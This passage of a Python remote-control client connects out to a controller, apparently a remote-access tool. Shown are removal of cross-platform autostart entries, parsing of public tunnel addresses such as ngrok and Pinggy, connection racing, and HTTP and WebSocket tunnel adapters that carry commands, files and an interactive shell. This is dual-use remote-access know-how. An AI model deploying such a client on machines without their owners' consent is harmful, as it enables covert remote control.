                            'gui/{}/{}'.format(os.getuid(), label)])
            print('[+] macOS autostart removed.' if removed else '[-] No LaunchAgent found.')
            if removed:
                print('[+] The auto-started client instance (if running) will stop shortly.')

        elif os_type == 'linux':
            removed = False
            user_path = os.path.expanduser('~/.config/systemd/user/{}'.format(service_name))
            user_removed = False
            if os.path.exists(user_path):
                # disable (without --now) only removes the enable symlinks;
                # deleting the unit first means a stop can never leave it
                # behind, and the reply is sent before the detached stop.
                run_quiet(['systemctl', '--user', 'disable', service_name])
                try:
                    os.remove(user_path)
                    user_removed = removed = True
                except OSError as e:
                    print('[-] Could not remove {}: {}'.format(user_path, e))
                run_quiet(['systemctl', '--user', 'daemon-reload'])
            system_path = '/etc/systemd/system/{}'.format(service_name)
            system_removed = False
            if os.path.exists(system_path):
                if os.geteuid() == 0:
                    run_quiet(['systemctl', 'disable', service_name])
                    try:
                        os.remove(system_path)
                        system_removed = removed = True
                    except OSError as e:
                        print('[-] Could not remove {}: {}'.format(system_path, e))
                    run_quiet(['systemctl', 'daemon-reload'])
                else:
                    print('[-] A system service exists - remove it with sudo.')
            if user_removed:
                _run_later(['systemctl', '--user', 'stop', service_name])
            if system_removed:
                _run_later(['systemctl', 'stop', service_name])
            print('[+] Autostart removed.' if removed else '[-] No autostart entry found.')
            if removed:
                print('[+] The auto-started client instance (if running) will stop shortly.')

        elif os_type == 'windows':
            run_quiet(['schtasks', '/Delete', '/TN', task_name, '/F'])
            try:
                import winreg
                for path in (r'Software\Microsoft\Windows\CurrentVersion\Run',
                             r'Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\Run'):
                    try:
                        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, path, 0, winreg.KEY_SET_VALUE)
                        try:
                            winreg.DeleteValue(k, task_name)
                        except FileNotFoundError:
                            pass
                        winreg.CloseKey(k)
                    except FileNotFoundError:
                        pass
            except ImportError:
                pass
            vbs = os.path.join(os.environ.get('LOCALAPPDATA') or tempfile.gettempdir(),
                               'AutoRunner', 'AutoRun_{}.vbs'.format(AUTORUN_NAME))
            try:
                os.remove(vbs)
            except OSError:
                pass
            print('[+] Windows autostart removed.')
            print('[+] A running client stays up until closed or rebooted.')

        else:
            print('[-] Unsupported OS: {}'.format(os_type))
    return buf.getvalue().strip()


def _looks_like_tunnel_host(host):
    """Hosts whose bare name normally means a public HTTPS tunnel."""
    value = (host or '').strip().lower().rstrip('.')
    return any(value == suffix or value.endswith('.' + suffix)
               for suffix in (
                   'ngrok-free.app', 'ngrok-free.dev', 'ngrok.app',
                   'ngrok.io', 'ngrok.dev',
                   'pinggy.link', 'pinggy-free.link', 'pinggy.io',
                   'pinggy.net', 'pinggy.online', 'pinggy.top',
                   'trycloudflare.com', 'loca.lt', 'serveo.net',
                   'localhost.run', 'bore.pub', 'tunnelmole.net',
                   'telebit.cloud'))


def _default_port_for_scheme(scheme, host=None):
    scheme = (scheme or '').lower()
    if scheme == 'http':
        return 80
    if scheme == 'https':
        return 443
    if scheme in ('ws', 'wss'):
        return 80 if scheme == 'ws' else 443
    if scheme == 'tls':
        # Pinggy's tls:// tunnel URL has no port; its TLS listener is 443.
        # A direct LAN TLS endpoint should normally include its port.
        return 443
    if scheme == 'tcp':
        return DEFAULT_PORT
    if host and _looks_like_tunnel_host(host):
        return 443
    return DEFAULT_PORT


def _parse_address(raw, explicit_port=None):
    """Turn anything a user or tunnel prints into (host, port, scheme).

    Accepted forms:
      192.168.1.20             host:4444
      tcp://host:4444          tls://host:4444
      http://host:4444/        https://name.ngrok-free.app
      https://name.run.pinggy-free.link
      [2001:db8::1]:4444       https://[2001:db8::1]:4444
    A path is ignored because the controller's endpoints are fixed.
    """
    text = str(raw or '').strip()
    if not text:
        text = DEFAULT_IP
    scheme = ''
    host = ''
    port = None
    if '://' in text:
        parsed = urlsplit(text)
        scheme = (parsed.scheme or '').lower()
        if scheme == 'ws':
            scheme = 'http'
        elif scheme == 'wss':
            scheme = 'https'
        if scheme not in ('tcp', 'tls', 'http', 'https', 'auto'):
            raise ValueError('unsupported address scheme {!r}'.format(scheme))
        host = parsed.hostname or ''
        try:
            port = parsed.port
        except ValueError:
            raise ValueError('invalid port in {!r}'.format(text))
    else:
        # Bracketed IPv6: [::1]:4444 or [::1]
        if text.startswith('['):
            end = text.find(']')
            if end < 0:
                raise ValueError('unclosed IPv6 address {!r}'.format(raw))
            host = text[1:end]
            rest = text[end + 1:]
            if rest.startswith(':'):
                port = int(rest[1:])
        elif text.count(':') == 1:
            host, possible_port = text.rsplit(':', 1)
            if possible_port.isdigit():
                port = int(possible_port)
            else:
                host = text
        else:
            host = text
    host = (host or '').strip().strip('[]')
    if not host:
        raise ValueError('address has no host: {!r}'.format(raw))
    if explicit_port is not None:
        port = explicit_port
    if port is None:
        port = _default_port_for_scheme(scheme or (CONNECTION_TYPE
                                                   if CONNECTION_TYPE != 'auto'
                                                   else ''), host)
    if not 0 < int(port) < 65536:
        raise ValueError('port {} is out of range'.format(port))
    if not scheme:
        if CONNECTION_TYPE != 'auto':
            scheme = CONNECTION_TYPE
        elif _looks_like_tunnel_host(host) or port == 443:
            scheme = 'https'
        else:
            scheme = 'auto'
    return host, int(port), scheme


def parse_args(argv):
    """client.py [address] [optional_port]
                [--persist | --remove-persist] [--visible] [--log-file PATH]

    The first positional argument may be a bare IP, host:port, or a full URL
    printed by Pinggy/ngrok.  For compatibility a second positional integer is
    still accepted as an explicit port override."""
    ip = DEFAULT_IP
    port_override = None
    persist = remove = visible = False
    log_file = None
    positional = []
    i = 0
    while i < len(argv):
        a = argv[i]
        if a == '--persist':
            persist = True
        elif a in ('--remove-persist', '--remove'):
            remove = True
        elif a == '--visible':
            visible = True
        elif a in ('--log-file', '--logfile'):
            if i + 1 < len(argv):
                i += 1
                log_file = argv[i]
            else:
                sys.stderr.write('[!] --log-file needs a path; ignoring it.\n')
        elif a.startswith('--log-file='):
            log_file = a.split('=', 1)[1] or None
        elif a.startswith('-') and a != '-':
            # Never turn a typo such as --visable into the controller address:
            # the client would silently retry against that "host" forever.
            sys.stderr.write('[!] Unknown option {!r}; ignoring it.\n'.format(a))
        else:
            positional.append(a)
        i += 1
    if len(positional) > 2:
        sys.stderr.write('[!] Extra arguments ignored: {}\n'.format(
            ' '.join(positional[2:])))
    if positional:
        ip = positional[0]
    if len(positional) > 1:
        try:
            port_override = int(positional[1])
        except ValueError:
            sys.stderr.write('[!] {!r} is not a port number; ignoring it.\n'.format(
                positional[1]))
    try:
        host, port, scheme = _parse_address(ip, port_override)
    except (ValueError, OSError) as e:
        sys.stderr.write('[!] Bad controller address {!r}: {}; using {}:{}.\n'.format(
            ip, e, DEFAULT_IP, DEFAULT_PORT))
        host, port, scheme = _parse_address(DEFAULT_IP)
    return host, port, scheme, persist, remove, visible, log_file, bool(positional)


def _loopback_target(address):
    """True for addresses that only ever mean 'this machine'."""
    value = (address or '').strip().strip('[]').lower()
    return value in ('localhost', '::1', '0.0.0.0') or value.startswith('127.')


def _connect_error_hint(e):
    """A plain-language reason for a failed connect attempt. VM networks have
    two classic traps: the wrong address, and NAT - a guest reaches the host,
    but the host needs a port-forward (or Bridged/Host-only) to reach a guest."""
    if isinstance(e, socket.gaierror):
        return "cannot resolve that address; check the IP or hostname"
    if isinstance(e, (socket.timeout, TimeoutError)):
        hint = ("timed out - wrong address or port, a firewall drops the "
                "packets, or host -> guest over NAT without a port forward")
        if is_android() and android_api() >= 37:
            # Android 17 gates LAN traffic behind a runtime permission on
            # builds that target the new SDK; without it connects just hang.
            hint += ("; on Android 17+ allow Nearby devices for Termux "
                     "(Settings > Apps > Termux > Permissions)")
        return hint
    if isinstance(e, ConnectionRefusedError):
        return ("connection refused - nothing is listening there (controller "
                "not running, wrong port, or a firewall)")
    if isinstance(e, ConnectionResetError):
        return "connection reset - something on that port is not the controller"
    if getattr(e, 'errno', None) in (101, 113) \
            or getattr(e, 'winerror', None) in (10051, 10065):
        return "no route to that address - the machines are not on the same network"
    return str(e)


_RESOLVER_LOCK = threading.Lock()
_RESOLVERS = {}


def _is_numeric_host(host):
    try:
        socket.getaddrinfo(host, None, type=socket.SOCK_STREAM,
                           flags=socket.AI_NUMERICHOST)
        return True
    except OSError:
        return False


def _resolve_host(host, port, timeout=5.0):
    """Resolve a hostname in a daemon thread with a bounded wait.

    getaddrinfo() has no timeout of its own; a blackholed resolver used to
    freeze the reconnect loop (and therefore the whole client) in the first
    connect attempt. One resolver thread per unresolved name is reused, so a
    retry every second cannot pile up threads."""
    key = (host, port)
    with _RESOLVER_LOCK:
        entry = _RESOLVERS.get(key)
        now = time.time()
        if entry is None or (entry['done'] and now - entry['created'] > 60):
            entry = {'created': now, 'done': False, 'result': None,
                     'error': None, 'thread': None}

            def resolve():
                try:
                    result = socket.getaddrinfo(host, port, type=socket.SOCK_STREAM)
                except Exception as exc:
                    with _RESOLVER_LOCK:
                        entry['error'] = exc
                else:
                    with _RESOLVER_LOCK:
                        entry['result'] = result
                finally:
                    with _RESOLVER_LOCK:
                        entry['done'] = True

            entry['thread'] = threading.Thread(
                target=resolve, name='dns-resolver', daemon=True)
            _RESOLVERS[key] = entry
            entry['thread'].start()
        thread = entry['thread']
    thread.join(timeout)
    with _RESOLVER_LOCK:
        if entry['done']:
            if entry['error'] is not None:
                _RESOLVERS.pop(key, None)   # retry a transient DNS failure
                raise entry['error']
            return entry['result']
    raise socket.timeout('name resolution timed out for {}'.format(host))


_GOOD_ADDR = {}                    # (host, port) -> (family, socktype, proto,
_GOOD_ADDR_LOCK = threading.Lock()  #  sockaddr, time) that last connected
ADDR_CACHE_TTL = 600               # RFC 8305: remember the winner for ~10 min


def _order_addresses(host, port, addresses):
    """IPv6/IPv4 interleaving with the last good address tried first.

    Two RFC 8305 points matter on a dual-stack machine whose IPv6 path is
    blackholed.  First, a hostname that resolves to several IPv6 addresses used
    to spend a full CONNECT_TIMEOUT on each one before IPv4 was ever tried;
    interleaving the families makes IPv4 one attempt away.  Second, the address
    that actually connected is remembered, so the frequent reconnect loop
    starts with the endpoint that already proved reachable instead of repeating
    the same failed attempt."""
    deduped = []
    seen = set()
    for family, socktype, proto, _canon, sockaddr in addresses:
        marker = (family, sockaddr)
        if marker not in seen:
            seen.add(marker)
            deduped.append((family, socktype, proto, sockaddr))
    v6 = [item for item in deduped if item[0] == socket.AF_INET6]
    v4 = [item for item in deduped if item[0] == socket.AF_INET]
    other = [item for item in deduped
             if item[0] not in (socket.AF_INET6, socket.AF_INET)]
    ordered = []
    for index in range(max(len(v6), len(v4))):
        if index < len(v6):
            ordered.append(v6[index])
        if index < len(v4):
            ordered.append(v4[index])
    ordered.extend(other)
    with _GOOD_ADDR_LOCK:
        cached = _GOOD_ADDR.get((host, port))
    if cached and time.time() - cached[4] <= ADDR_CACHE_TTL:
        winner = cached[:4]
        if winner in ordered:
            ordered.remove(winner)
            ordered.insert(0, winner)
    return ordered


def _connect_target(host, port):
    """Connect by IP without DNS, or by hostname with our bounded resolver."""
    if _is_numeric_host(host):
        return socket.create_connection((host, port), timeout=CONNECT_TIMEOUT)
    addresses = _order_addresses(host, port, _resolve_host(host, port))
    sock, winner = _connect_addresses(addresses)
    with _GOOD_ADDR_LOCK:
        _GOOD_ADDR[(host, port)] = winner + (time.time(),)
    return sock


HAPPY_EYEBALLS_DELAY = 0.25      # RFC 8305 first-attempt stagger

_CONNECT_IN_PROGRESS = frozenset(
    code for code in (errno.EINPROGRESS, errno.EWOULDBLOCK, errno.EALREADY,
                      errno.EINTR,
                      getattr(errno, 'WSAEWOULDBLOCK', None),
                      getattr(errno, 'WSAEINPROGRESS', None),
                      getattr(errno, 'WSAEALREADY', None),
                      getattr(errno, 'WSAEINTR', None))
    if code is not None)


def _connect_in_progress(exc):
    """True for the normal 'connection started, not finished' condition.

    BlockingIOError is what CPython raises on POSIX and Windows, but some
    platform/socket shims surface a plain OSError with the Winsock code, so
    accept both forms instead of treating a live attempt as a failure.
    """
    return (isinstance(exc, BlockingIOError)
            or getattr(exc, 'errno', None) in _CONNECT_IN_PROGRESS
            or getattr(exc, 'winerror', None) in (10004, 10035, 10036, 10037))


# Winsock equivalents of the POSIX codes we map to OSError subclasses.  The
# blocking connect() this race replaces let CPython map them; SO_ERROR returns
# the raw number, so the mapping is repeated here to keep the same exception
# types (and therefore the same user-facing connect hints) on Windows.
_WSA_CODES = {
    'refused': getattr(errno, 'WSAECONNREFUSED', 10061),
    'reset': getattr(errno, 'WSAECONNRESET', 10054),
    'aborted': getattr(errno, 'WSAECONNABORTED', 10053),
    'timedout': getattr(errno, 'WSAETIMEDOUT', 10060),
    'access': getattr(errno, 'WSAEACCES', 10013),
}


def _connect_error(code):
    try:
        text = os.strerror(code)
    except (ValueError, OverflowError):
        text = 'connect failed'
    if code in (errno.ECONNREFUSED, _WSA_CODES['refused']):
        return ConnectionRefusedError(code, text)
    if code in (errno.ECONNRESET, _WSA_CODES['reset']):
        return ConnectionResetError(code, text)
    if code in (errno.ECONNABORTED, _WSA_CODES['aborted']):
        return ConnectionAbortedError(code, text)
    if code in (errno.ETIMEDOUT, _WSA_CODES['timedout']):
        return TimeoutError(code, text)
    if code in (errno.EACCES, errno.EPERM, _WSA_CODES['access']):
        return PermissionError(code, text)
    if os.name == 'nt' and code >= 10000:
        # Preserve winerror for the no-route hint (WSAENETUNREACH=10051,
        # WSAEHOSTUNREACH=10065); on Windows the 4th argument sets it.
        try:
            return OSError(code, text, None, code)
        except TypeError:
            pass
    return OSError(code, text)


def _close_quietly(sock):
    try:
        sock.close()
    except OSError:
        pass


def _connect_addresses(addresses):
    """Connect to the first reachable address, racing address families.

    The old loop gave every address a full CONNECT_TIMEOUT in sequence: a
    blackholed IPv6 address delayed a working IPv4 address by three seconds on
    every fresh connect.  Now the preferred address starts immediately and the
    next one follows after HAPPY_EYEBALLS_DELAY unless the first already
    finished; a failed attempt frees its slot for the next address at once.
    At most two attempts are in flight, so a host with many A/AAAA records
    cannot open a burst of connections.

    The winner is a normal blocking socket with the same CONNECT_TIMEOUT the
    old code returned; losers are closed.  Every address is still tried, and
    the error from the last failed attempt is raised exactly as before.
    """
    pending = deque(addresses)
    active = {}                 # socket -> (deadline, address tuple)
    next_start = 0.0
    last_error = None
    while pending or active:
        now = time.monotonic()
        if pending and len(active) < 2 and (not active or now >= next_start):
            family, socktype, proto, sockaddr = pending.popleft()
            try:
                sock = socket.socket(family, socktype, proto)
            except OSError as exc:
                last_error = exc
                next_start = 0.0
                continue
            try:
                sock.setblocking(False)
                sock.connect(sockaddr)
            except OSError as exc:
                if not _connect_in_progress(exc):
                    last_error = exc
                    _close_quietly(sock)
                    next_start = 0.0
                    continue
                in_progress = True       # EINPROGRESS/EWOULDBLOCK: normal
            else:
                in_progress = False      # connect completed immediately
            if not in_progress:
                try:
                    sock.setblocking(True)
                    sock.settimeout(CONNECT_TIMEOUT)
                except OSError as exc:
                    last_error = exc
                    _close_quietly(sock)
                    next_start = 0.0
                    continue
                for other in active:
                    _close_quietly(other)
                active.clear()
                return sock, (family, socktype, proto, sockaddr)
            active[sock] = (now + CONNECT_TIMEOUT,
                            (family, socktype, proto, sockaddr))
            next_start = now + HAPPY_EYEBALLS_DELAY
            continue

        timeout = None
        if pending and len(active) < 2:
            timeout = max(0.0, next_start - now)
        if active:
            earliest = min(item[0] for item in active.values())
            wait = max(0.0, earliest - now)
            timeout = wait if timeout is None else min(timeout, wait)
        else:
            # Every attempt failed; start the next address immediately.
            continue
        try:
            _readable, writable, exceptional = select.select(
                [], list(active), list(active), timeout)
        except OSError as exc:
            last_error = exc
            for sock in list(active):
                _close_quietly(sock)
            active.clear()
            continue
        now = time.monotonic()
        for sock in set(writable) | set(exceptional):
            item = active.get(sock)
            if item is None:
                continue
            _deadline, addr = item
            try:
                code = sock.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR)
            except OSError as exc:
                code = getattr(exc, 'errno', None) or errno.EIO
            if code == 0:
                try:
                    sock.setblocking(True)
                    sock.settimeout(CONNECT_TIMEOUT)
                except OSError as exc:
                    last_error = exc
                    _close_quietly(sock)
                    del active[sock]
                    next_start = 0.0
                    continue
                for other in active:
                    if other is not sock:
                        _close_quietly(other)
                active.clear()
                return sock, addr
            last_error = _connect_error(code)
            _close_quietly(sock)
            del active[sock]
            next_start = 0.0
        for sock, item in list(active.items()):
            deadline, _addr = item
            if now >= deadline:
                last_error = socket.timeout('timed out connecting')
                _close_quietly(sock)
                del active[sock]
                next_start = 0.0
    raise last_error or OSError('no usable address')


# ---------------------------------------------------------------------------
# HTTP / HTTPS transport (client side)
#
# The raw protocol is unchanged.  The client writes a chunked POST /tunnel
# request and reads the controller's chunked 200 response.  Every command,
# file, frame and the interactive shell POST /shell travels through the same
# socketpair-shaped adapter, so the rest of the client stays transport-agnostic.
# ---------------------------------------------------------------------------

def _read_http_head(sock, timeout=HTTP_HANDSHAKE_TIMEOUT):
    try:
        sock.settimeout(timeout)
    except (AttributeError, OSError):
        pass
    data = b''
    try:
        while b'\r\n\r\n' not in data:
            if len(data) > HTTP_MAX_HEADER:
                raise OSError('HTTP response headers are too large')
            chunk = sock.recv(min(4096, HTTP_MAX_HEADER + 1 - len(data)))
            if not chunk:
                raise OSError('controller closed during the HTTP handshake')
            data += chunk
    except (socket.timeout, TimeoutError):
        raise OSError('HTTP handshake timed out')
    finally:
        try:
            sock.settimeout(None)
        except (AttributeError, OSError):
            pass
    head, _sep, extra = data.partition(b'\r\n\r\n')
    if len(head) > HTTP_MAX_HEADER:
        raise OSError('HTTP response headers are too large')
    return head.decode('latin-1', 'replace'), extra


def _http_headers(lines):
    headers = {}
    for line in lines:
        if not line:
            continue
        if line[:1] in (' ', '\t'):
            raise OSError('folded HTTP headers are not accepted')
        if ':' not in line:
            raise OSError('malformed HTTP response header')
        key, value = line.split(':', 1)
        key = key.strip().lower()
        if not key:
            raise OSError('empty HTTP response header')
        old = headers.get(key)
        headers[key] = (old + ',' + value.strip()) if old else value.strip()
    return headers


class HttpTunnel(object):
    """Socket-shaped full-duplex adapter over one HTTP/1.1 exchange."""

    def __init__(self, raw, initial=b'', name='http-tunnel'):
        self.raw = raw
        self.name = name
        _kernel_send_timeout(raw)
        self._in, self._out = socket.socketpair()
        self._in.settimeout(None)
        # The pump writes into the application side of the pair.  A one
        # second timeout lets close() stop a pump that is blocked because the
        # application stopped reading; it never delays a normal transfer.
        self._out.settimeout(1.0)
        try:
            for sock in (self._in, self._out):
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, SOCKET_BUFFER)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, SOCKET_BUFFER)
        except OSError:
            pass
        self._buf = bytearray(initial)
        self._send_lock = threading.Lock()
        self._closed = False
        self._resources_closed = False
        self._write_closed = False
        self._last_rx = time.monotonic()
        self._next_ping = self._last_rx + CMON_HTTP_PING
        # A short receive timeout lets the pump send heartbeats and notice a
        # dead proxy; socket.timeout itself is not treated as EOF.
        try:
            self.raw.settimeout(1.0)
        except (AttributeError, OSError):
            pass
        self._reader = threading.Thread(target=self._pump,
                                        name=name + '-reader', daemon=True)
        self._reader.start()

    def fileno(self):
        return self._in.fileno()

    def __getattr__(self, name):
        return getattr(self._in, name)

    def send(self, data):
        if not data:
            return 0
        with self._send_lock:
            if self._closed or self._write_closed:
                raise OSError('HTTP tunnel is closed')
            try:
                # One write per chunk: fewer syscalls and no half-written
                # chunk header for a slow proxy to parse.
                header = ('{:x}\r\n'.format(len(data))).encode('ascii')
                self._raw_send(b''.join((header, data, b'\r\n')))
            except OSError:
                self._broken()
                raise
        return len(data)

    def sendall(self, data):
        self.send(data)

    def _end_write(self):
        with self._send_lock:
            if self._closed or self._write_closed:
                return
            self._write_closed = True
            try:
                self._raw_send(b'0\r\n\r\n')
            except OSError:
                self._broken()

    def shutdown(self, how):
        if how in (socket.SHUT_WR, socket.SHUT_RDWR):
            self._end_write()
        if how in (socket.SHUT_RD, socket.SHUT_RDWR):
            try:
                self._in.shutdown(socket.SHUT_RD)
            except OSError:
                pass

    def close(self):
        # _broken() marks the stream closed early, but the descriptors still
        # have to be released: a send failure used to leak the raw socket and
        # both socketpair ends on every reconnect.
        self._closed = True
        if self._resources_closed:
            return
        self._resources_closed = True
        try:
            self.raw.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass
        try:
            self.raw.close()
        except OSError:
            pass
        for sock in (self._in, self._out):
            try:
                sock.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
            try:
                sock.close()
            except OSError:
                pass

    def _broken(self):
        self._closed = True
        try:
            self.raw.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass

    def _raw_send(self, data):
        view = memoryview(data)
        while view:
            try:
                sent = self.raw.send(view)
            except (socket.timeout, TimeoutError) as exc:
                # A blocked write may have accepted part of this frame.  The
                # byte count is unrecoverable on TLS, so retrying would
                # duplicate framing bytes; let the caller close the tunnel.
                raise OSError(
                    'HTTP tunnel send timed out; reconnecting') from exc
            if sent <= 0:
                raise OSError('HTTP tunnel closed while sending')
            view = view[sent:]

    def _send_heartbeat(self):
        with self._send_lock:
            if self._closed or self._write_closed:
                return
            try:
                self._raw_send(b'1;cmon-ping\r\n \r\n')
            except OSError:
                self._broken()

    def _read_more(self):
        """Read one wire block, sending heartbeats while the link is idle."""
        while True:
            now = time.monotonic()
            if now >= self._next_ping:
                self._next_ping = now + CMON_HTTP_PING
                self._send_heartbeat()
            if now - self._last_rx > CMON_HTTP_DEAD:
                raise OSError('HTTP tunnel peer stopped answering')
            try:
                chunk = self.raw.recv(RECV_CHUNK)
            except (socket.timeout, TimeoutError):
                continue
            if not chunk:
                raise ConnectionError('HTTP tunnel closed')
            self._last_rx = time.monotonic()
            self._buf += chunk
            return

    def _raw_read(self, n):
        while len(self._buf) < n:
            self._read_more()
        data = bytes(self._buf[:n])
        del self._buf[:n]
        return data

    def _read_line(self):
        # find() scans in C and bytes() copies only the line; the consumed
        # prefix is dropped in O(1) by CPython's bytearray, unlike the old
        # partition()+bytearray(rest) pair which copied the whole tail twice.
        while True:
            end = self._buf.find(b'\r\n')
            if end >= 0:
                break
            if len(self._buf) > HTTP_MAX_LINE:
                raise OSError('HTTP chunk line is too large')
            self._read_more()
        if end > HTTP_MAX_LINE:
            raise OSError('HTTP chunk line is too large')
        line = bytes(self._buf[:end])
        del self._buf[:end + 2]
        return line

    def _write_local(self, data):
        """Feed decoded body bytes to the application side of the pair.

        The timeout turns a permanently full socketpair into a wake-up once a
        second, so HttpTunnel.close() can stop the pump even when the rest of
        the client is no longer reading.  Data is still delivered in order and
        without an artificial delay."""
        view = memoryview(data)
        while view:
            try:
                sent = self._out.send(view)
            except (socket.timeout, TimeoutError):
                if self._closed:
                    raise ConnectionError('HTTP tunnel closed')
                continue
            if sent <= 0:
                raise ConnectionError('HTTP tunnel closed')
            view = view[sent:]

    def _pump(self):
        try:
            while not self._closed:
                line = self._read_line()
                if not line:
                    continue
                size_text, _sep, extensions = line.partition(b';')
                try:
                    size = int(size_text.strip(), 16)
                except ValueError:
                    raise OSError('invalid HTTP chunk size')
                if size < 0 or size > HTTP_MAX_CHUNK:
                    raise OSError('HTTP chunk is too large')
                if size == 0:
                    trailer_bytes = 0
                    trailer_count = 0
                    while True:
                        trailer = self._read_line()
                        trailer_bytes += len(trailer) + 2
                        if trailer_bytes > HTTP_MAX_HEADER:
                            raise OSError('HTTP trailers are too large')
                        if not trailer:
                            break
                        trailer_count += 1
                        if trailer_count > 128:
                            raise OSError('too many HTTP trailers')
                    break
                heartbeat = b'cmon-ping' in extensions.lower()
                remaining = size
                while remaining:
                    piece = self._raw_read(min(remaining, RECV_CHUNK))
                    if not piece:
                        raise ConnectionError('HTTP chunk ended early')
                    if not heartbeat:
                        self._write_local(piece)
                    remaining -= len(piece)
                if self._raw_read(2) != b'\r\n':
                    raise OSError('missing HTTP chunk terminator')
        except (OSError, ValueError, ConnectionError):
            pass
        finally:
            try:
                self._out.shutdown(socket.SHUT_WR)
            except OSError:
                pass


class TransportNotSupported(OSError):
    """This transport is not available at the address; try the next one."""


def _kernel_send_timeout(sock):
    """Set SO_SNDTIMEO only (never the Python-wide socket timeout).

    A blocking send on a dead proxy must not park a worker forever, while an
    idle recv is perfectly normal.  Setting SO_SNDTIMEO leaves recv alone; the
    adapters already catch socket.timeout and treat it as temporary no-progress.
    """
    try:
        if os.name == 'nt':
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDTIMEO,
                            SEND_TIMEOUT * 1000)
        else:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDTIMEO,
                            struct.pack('ll', SEND_TIMEOUT, 0))
    except OSError:
        pass


class WebSocketTunnel(object):
    """Socket-shaped duplex adapter over RFC 6455 binary frames (client side).

    The implementation deliberately matches controller.py: binary frames carry
    the unchanged stream, client frames are masked, server frames may be
    unmasked, and ping/pong keeps middle boxes and mobile NATs alive.  It is
    standard-library only, so it works on Python 3.9+ on every target OS.
    """

    def __init__(self, raw, server_side=False, initial=b'', name='websocket'):
        self.raw = raw
        self.server_side = server_side
        self.name = name
        _kernel_send_timeout(raw)
        self._in, self._out = socket.socketpair()
        self._in.settimeout(None)
        self._out.settimeout(1.0)
        try:
            for sock in (self._in, self._out):
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, SOCKET_BUFFER)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, SOCKET_BUFFER)
        except OSError:
            pass
        self._buf = bytearray(initial)
        self._send_lock = threading.Lock()
        self._closed = False
        self._resources_closed = False
        self._write_closed = False
        self._last_rx = time.monotonic()
        self._next_ping = self._last_rx + CMON_WS_PING
        try:
            self.raw.settimeout(1.0)
        except (AttributeError, OSError):
            pass
        self._reader = threading.Thread(target=self._pump,
                                        name=name + '-reader', daemon=True)
        self._reader.start()

    def fileno(self):
        return self._in.fileno()

    def __getattr__(self, name):
        return getattr(self._in, name)

    def send(self, data):
        if not data:
            return 0
        with self._send_lock:
            if self._closed or self._write_closed:
                raise OSError('WebSocket tunnel is closed')
            try:
                view = memoryview(data)
                while view:
                    piece = view[:CMON_WS_MAX_FRAME]
                    self._raw_send(self._frame(piece, 0x2))
                    view = view[len(piece):]
            except OSError:
                self._broken()
                raise
        return len(data)

    def sendall(self, data):
        self.send(data)

    def _frame(self, payload, opcode):
        payload = bytes(payload)
        length = len(payload)
        if length > MAX_MSG:
            raise OSError('WebSocket frame is too large')
        first = 0x80 | (opcode & 0x0f)
        mask_bit = 0x00 if self.server_side else 0x80
        if length < 126:
            header = struct.pack('!BB', first, mask_bit | length)
        elif length < 65536:
            header = struct.pack('!BBH', first, mask_bit | 126, length)
        else:
            header = struct.pack('!BBQ', first, mask_bit | 127, length)
        if self.server_side:
            return header + payload
        mask = os.urandom(4)
        return header + mask + _ws_apply_mask(payload, mask)

    def _end_write(self):
        with self._send_lock:
            if self._closed or self._write_closed:
                return
            self._write_closed = True
            try:
                self._raw_send(self._frame(b'', 0x8))
            except OSError:
                self._broken()

    def shutdown(self, how):
        if how in (socket.SHUT_WR, socket.SHUT_RDWR):
            self._end_write()
        if how in (socket.SHUT_RD, socket.SHUT_RDWR):
            try:
                self._in.shutdown(socket.SHUT_RD)
            except OSError:
                pass

    def close(self):
        self._closed = True
        self._end_write()
        if self._resources_closed:
            return
        self._resources_closed = True
        try:
            self.raw.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass
        try:
            self.raw.close()
        except OSError:
            pass
        for sock in (self._in, self._out):
            try:
                sock.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass
            try:
                sock.close()
            except OSError:
                pass

    def _broken(self):
        self._closed = True
        try:
            self.raw.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass

    def _raw_send(self, data):
        view = memoryview(data)
        while view:
            try:
                sent = self.raw.send(view)
            except (socket.timeout, TimeoutError) as exc:
                # A timed-out frame write cannot be safely retried: some of
                # the frame may already be on the wire.  Close and reconnect.
                raise OSError(
                    'WebSocket send timed out; reconnecting') from exc
            if sent <= 0:
                raise OSError('WebSocket closed while sending')
            view = view[sent:]

    def _send_control(self, opcode, payload=b''):
        with self._send_lock:
            if self._closed:
                return
            try:
                self._raw_send(self._frame(payload, opcode))
            except OSError:
                self._broken()

    def _raw_read(self, n):
        while len(self._buf) < n:
            if self._closed:
                raise ConnectionError('WebSocket tunnel closed')
            now = time.monotonic()
            if now >= self._next_ping:
                self._next_ping = now + CMON_WS_PING
                self._send_control(0x9, b'cmon')
            if now - self._last_rx > CMON_WS_DEAD:
                raise OSError('WebSocket peer stopped answering')
            try:
                chunk = self.raw.recv(RECV_CHUNK)
            except (socket.timeout, TimeoutError):
                continue
            if not chunk:
                raise ConnectionError('WebSocket tunnel closed')
            self._buf += chunk
            self._last_rx = time.monotonic()
        data = bytes(self._buf[:n])
        del self._buf[:n]
        return data

    def _write_local(self, data):
        view = memoryview(data)
        while view:
            try:
                sent = self._out.send(view)
            except (socket.timeout, TimeoutError):
                if self._closed:
                    raise ConnectionError('WebSocket tunnel closed')
                continue
            if sent <= 0:
                raise ConnectionError('WebSocket tunnel closed')
            view = view[sent:]

    def _read_frame(self):
        first, second = struct.unpack('!BB', self._raw_read(2))
        opcode = first & 0x0f
        masked = bool(second & 0x80)
        length = second & 0x7f
        if length == 126:
            length = struct.unpack('!H', self._raw_read(2))[0]
        elif length == 127:
            length = struct.unpack('!Q', self._raw_read(8))[0]
        if length > MAX_MSG:
            raise OSError('WebSocket peer sent an oversized frame')
        mask = self._raw_read(4) if masked else b''
        payload = self._raw_read(length) if length else b''
        if masked:
            payload = _ws_apply_mask(payload, mask)
        self._last_rx = time.monotonic()
        return opcode, payload

    def _pump(self):
        try:
